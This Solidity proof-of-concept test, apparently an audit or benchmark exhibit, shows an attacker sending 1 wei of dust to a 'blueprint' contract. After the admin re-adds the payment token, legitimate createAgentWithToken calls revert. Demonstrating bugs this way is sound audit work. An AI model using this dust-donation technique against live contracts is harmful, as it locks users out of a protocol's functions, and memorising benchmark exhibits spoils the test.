// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9117_L09_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Setup: enable payment token and set create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Fund victim and approve protocol
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Probe before: legitimate createAgentWithToken must succeed
        bytes32 pid1 = keccak256("pid1");
        vm.prank(victim);
        bool okBefore = _probe(
            "createAgent",
            address(blueprint),
            abi.encodeCall(
                blueprint.createAgentWithToken,
                (pid1, "proposal", address(0), "url", address(mockToken))
            )
        );
        assertTrue(okBefore, "before probe failed");

        // Attack: attacker donates 1 wei dust directly to blueprint
        mockToken.mint(attacker, 1);
        vm.prank(attacker);
        mockToken.transfer(address(blueprint), 1);

        // Admin removes and re-adds payment address with same cost
        blueprint.removePaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Probe after: fresh legitimate createAgentWithToken should revert if bricked
        bytes32 pid2 = keccak256("pid2");
        vm.prank(victim);
        bool okAfter = _probe(
            "createAgent",
            address(blueprint),
            abi.encodeCall(
                blueprint.createAgentWithToken,
                (pid2, "proposal", address(0), "url", address(mockToken))
            )
        );
        assertFalse(okAfter, "after probe should revert if bricked");
    }
}
